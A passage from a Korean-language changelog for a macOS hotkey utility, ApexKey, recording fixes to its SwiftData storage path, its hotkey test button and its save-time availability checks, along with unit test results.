  - 수정: 경로가 없으면 `NSWorkspace.urlForApplication(withBundleIdentifier:)`로 LaunchServices에서 앱 URL 해석 후 `open`
  - 스모크 테스트 추가: `com.apple.Safari`/`com.movist.MovistPro` 등록 앱 URL 해석 확인
- 단위 테스트 11건 통과, debug 빌드/설치 완료 (`~/Applications/ApexKey.app`)

## 2026-09-02 macos — "단축키가 안 먹는" 근본 원인 + 테스트 실동작 (T-024, T-025, T-026)

- **SwiftData 전용 저장소 경로** (`ConfigStore`) — 원인: 기본 경로 `~/Library/Application Support/default.store`가 다른 SwiftData 앱(채팅 앱)과 공유되어 스키마 충돌 → `ModelContainer` 생성 실패 → `addBinding`이 핫키 등록 전에 조기 반환되어 "저장 후 단축키 미동작"이 발생
  - 저장소 URL을 `~/Library/Application Support/com.borasarang.ApexKey/default.store`로 격리 (디렉토리 생성 포함)
  - 회귀 테스트 `ApexKeyStoreTests` 2건 추가 (전용 URL 컨테이너 생성·영속, 서로 다른 컨테이너 무충돌)
- **테스트 버튼 실제 액션 실행** (`HotKeyRecorderView` + 호출부 6곳)
  - `onTest` 프리뷰 추가: 테스트 키 감지 시 실제 액션(메뉴 명령/앱 실행·토글/시스템/스크립트/새액션/패널 토글) 수행
  - 실행 실패 시 "단축키는 감지됐지만 실행에 실패" 안내 (`testFailed`)
- **메뉴 명령 동작 방식 개선** (`AppDetailView`/`ActionExecutor`/`MenuEnumerator`)
  - 메뉴 명령 `onlyWhenAppActive=false` — 전면 여부와 무관하게 실행
  - 실행 시 대상 앱을 `AppSwitcher.activate`로 전면화 후 비동기 AX press
  - `findAXElement`를 leaf(`AXMenuItemRole`·하위 없음) 우선 매칭으로 개선 — 상단 메뉴 이름과 충돌 방지
- 참고: 기존 데이터는 점유된 default.store에 있어 소실 — 단축키 재설정 필요
- 단위 테스트 10건 통과, debug 빌드/설치 완료 (`~/Applications/ApexKey.app`)

## 2026-09-02 macos — 단축키 저장 검증 (T-022, T-023)

- **핫키 저장 플로우 개선** (`HotKeyRecorderView`)
  - "저장" 시 중복/사용 가능 여부를 먼저 검사
  - 사용 가능 → "적용되었습니다" 안내 후 3초 뒤 자동 닫힘
  - 중복/사용 불가 → 사유 안내 후 재입력 가능 (즉시 닫히지 않음)
  - 신규 "테스트" 버튼: 실제 등록 후 눌림을 확인해 성공/실패 표시
- **등록 가능성 검증 추가** (`HotKeyService`)
  - `isComboAvailable(_:)`: 임시 등록(RegisterEventHotKey) 후 즉시 해제로 시스템 점유 여부 판별
  - `beginTest`/`endTest`: 테스트용 임시 등록
- **교체 대상 조합 제외** (`HotKeyCombo.matches(_:)` + 호출부 배포)
  - 패널 토글 / 시스템 동작 / 앱 실행·토글 / 스크립트 단축키 재지정 시 같은 조합 허용
- 단위 테스트 8건 통과, debug 빌드/설치 완료 (`~/Applications/ApexKey.app`)